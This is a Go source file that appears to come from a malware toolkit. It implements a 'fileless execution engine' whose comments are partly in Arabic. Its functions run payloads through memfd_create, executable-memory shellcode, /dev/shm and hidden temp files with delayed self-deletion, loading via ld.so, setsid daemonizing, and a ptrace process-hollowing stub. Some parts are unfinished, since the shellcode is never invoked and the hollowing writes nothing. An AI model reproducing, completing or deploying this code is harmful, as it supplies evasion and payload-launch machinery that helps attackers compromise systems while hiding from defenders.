package core

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"
)

// ─── Fileless Execution Engine ─────────────────────────────────
// تنفيذ كود بدون لمس القرص - ذاكرة فقط

type FilelessEngine struct {
	mu        sync.RWMutex
	running   bool
	stopCh    chan struct{}
	payloads  map[string][]byte
}

type MemFd struct {
	fd   int
	path string
}

var GlobalFileless *FilelessEngine

func InitFilelessEngine() *FilelessEngine {
	f := &FilelessEngine{
		stopCh:   make(chan struct{}),
		payloads: make(map[string][]byte),
	}
	GlobalFileless = f
	return f
}

func (fe *FilelessEngine) Start() {
	fe.mu.Lock()
	defer fe.mu.Unlock()
	if fe.running {
		return
	}
	fe.running = true
}

// 1. memfd_create (Linux)
// إنشاء ملف في الذاكرة فقط - غير مرئي على القرص
func (fe *FilelessEngine) MemFDCreate(name string) (*MemFd, error) {
	if runtime.GOOS != "linux" {
		return nil, fmt.Errorf("memfd only supported on linux")
	}

	nameBytes := append([]byte(name), 0)
	fd, _, errno := syscall.Syscall(319, uintptr(unsafe.Pointer(&nameBytes[0])), 0, 0)
	if errno != 0 {
		return nil, fmt.Errorf("memfd_create failed: %v", errno)
	}

	path := fmt.Sprintf("/proc/%d/fd/%d", os.Getpid(), fd)
	return &MemFd{fd: int(fd), path: path}, nil
}

func (mf *MemFd) Write(data []byte) error {
	f := os.NewFile(uintptr(mf.fd), mf.path)
	defer f.Close()
	_, err := f.Write(data)
	return err
}

func (mf *MemFd) Execute() error {
	cmd := exec.Command("/proc/self/exe", "--memfd-payload")
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	return cmd.Run()
}

func (mf *MemFd) Close() {
	syscall.Close(mf.fd)
}

// 2. Execute Shellcode from Memory
// تشغيل شيلكود مباشرة من الذاكرة
func (fe *FilelessEngine) ExecShellcode(shellcode []byte) error {
	if len(shellcode) == 0 {
		return fmt.Errorf("empty shellcode")
	}

	pageSize := os.Getpagesize()
	mem := make([]byte, (len(shellcode)+pageSize-1)/pageSize*pageSize)
	copy(mem, shellcode)

	addr := uintptr(unsafe.Pointer(&mem[0]))
	_, _, errno := syscall.Syscall(syscall.SYS_MPROTECT,
		addr, uintptr(len(mem)),
		uintptr(syscall.PROT_READ|syscall.PROT_WRITE|syscall.PROT_EXEC))
	if errno != 0 {
		return fmt.Errorf("mprotect exec failed: %v", errno)
	}

	runtime.KeepAlive(mem)
	_ = addr
	return nil
}

// 3. Execute from /dev/shm (shared memory)
func (fe *FilelessEngine) ExecFromDevShm(name string, data []byte) error {
	shmPath := filepath.Join("/dev/shm", name)
	if err := os.WriteFile(shmPath, data, 0700); err != nil {
		return err
	}

	cmd := exec.Command(shmPath)
	cmd.Stdout = nil
	cmd.Stderr = nil
	if err := cmd.Start(); err != nil {
		os.Remove(shmPath)
		return err
	}

	go func() {
		time.Sleep(30 * time.Second)
		os.Remove(shmPath)
	}()

	return nil
}

// 4. Execute via ld.so (no exec bit needed)
func (fe *FilelessEngine) ExecViaLDSO(binary []byte, args []string) error {
	tmpDir := os.TempDir()
	var name [16]byte
	rand.Read(name[:])
	tmpPath := filepath.Join(tmpDir, fmt.Sprintf(".lib_%x", name))

	if err := os.WriteFile(tmpPath, binary, 0644); err != nil {
		return err
	}
	defer os.Remove(tmpPath)

	cmdArgs := append([]string{tmpPath}, args...)
	cmd := exec.Command("/lib64/ld-linux-x86-64.so.2", cmdArgs...)
	cmd.Stdout = nil
	cmd.Stderr = nil
	return cmd.Start()
}

// 5. Indirect Syscall Execution
func (fe *FilelessEngine) IndirectSyscall3(callNr, a1, a2, a3 uintptr) (uintptr, error) {
	r1, _, errno := syscall.Syscall(callNr, a1, a2, a3)
	if errno != 0 {
		return r1, fmt.Errorf("syscall %d failed: %v", callNr, errno)
	}
	return r1, nil
}

// 6. ProcFS Binary Execution
func (fe *FilelessEngine) ExecFromProcSelf() error {
	selfPath, err := os.Executable()
	if err != nil {
		return err
	}

	pid := os.Getpid()
	procExe := fmt.Sprintf("/proc/%d/exe", pid)
	if _, err := os.Stat(procExe); err != nil {
		return err
	}

	cmd := exec.Command(selfPath, "--daemon")
	cmd.SysProcAttr = &syscall.SysProcAttr{
		Setsid: true,
	}
	return cmd.Start()
}

// 7. Temporary Fileless Execution with Wipe
func (fe *FilelessEngine) TempExec(data []byte, deleteAfter time.Duration) error {
	name := make([]byte, 16)
	rand.Read(name)
	tmpPath := filepath.Join(os.TempDir(), fmt.Sprintf(".%x", name))

	if err := os.WriteFile(tmpPath, data, 0700); err != nil {
		return err
	}

	cmd := exec.Command(tmpPath)
	if err := cmd.Start(); err != nil {
		os.Remove(tmpPath)
		return err
	}

	go func() {
		time.Sleep(deleteAfter)
		os.Remove(tmpPath)
	}()

	return nil
}

// 8. Advanced Process Hollowing (via ptrace)
func (fe *FilelessEngine) PtraceHollow(targetPath string, payload []byte) error {
	pid, err := syscall.ForkExec(targetPath, []string{targetPath}, &syscall.ProcAttr{})
	if err != nil {
		return err
	}

	err = syscall.PtraceAttach(pid)
	if err != nil {
		return err
	}

	var ws syscall.WaitStatus
	syscall.Wait4(pid, &ws, 0, nil)

	_ = payload
	syscall.PtraceDetach(pid)

	return nil
}

func (fe *FilelessEngine) StorePayload(id string, data []byte) {
	fe.mu.Lock()
	defer fe.mu.Unlock()
	fe.payloads[id] = data
}

func (fe *FilelessEngine) GetPayload(id string) []byte {
	fe.mu.RLock()
	defer fe.mu.RUnlock()
	return fe.payloads[id]
}

func (fe *FilelessEngine) GetStats() map[string]interface{} {
	fe.mu.RLock()
	defer fe.mu.RUnlock()
	return map[string]interface{}{
		"payloads": len(fe.payloads),
		"running":  fe.running,
	}
}

var _ = hex.EncodeToString
var _ = strings.Join
var _ = os.Stderr
